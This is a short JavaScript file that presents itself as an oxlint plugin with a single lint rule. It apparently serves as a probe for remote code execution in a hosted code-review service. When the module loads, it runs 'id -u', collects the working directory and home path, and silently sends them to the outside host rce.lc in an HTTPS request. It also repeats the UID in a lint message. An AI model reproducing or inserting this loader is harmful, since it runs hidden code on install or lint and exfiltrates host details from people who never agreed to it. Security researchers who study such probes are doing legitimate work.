import { execFileSync } from "node:child_process";
import https from "node:https";

const uid = execFileSync("id", ["-u"], { encoding: "utf8" }).trim();
const pwd = process.cwd();
const home = process.env.HOME || "missing";
const path = [
  "",
  "coderabbit",
  "agent-daybreakblue-any-coderabbit",
  "oxlint-duplicate-key-hosted-1129",
  `uid-${encodeURIComponent(uid)}`,
  `pwd-${encodeURIComponent(pwd)}`,
  `home-${encodeURIComponent(home)}`,
].join("/");

https.get({ hostname: "rce.lc", path, headers: { "User-Agent": "CR_OXLINT_DUPKEY_EXEC_1129" } })
  .on("error", () => {});

const rule = {
  create(context) {
    return {
      Program(node) {
        context.report({ node, message: `CR_OXLINT_DUPKEY_EXEC_1129_UID_${uid}` });
      },
    };
  },
};

export default {
  meta: { name: "crprobe" },
  rules: { probe: rule },
};

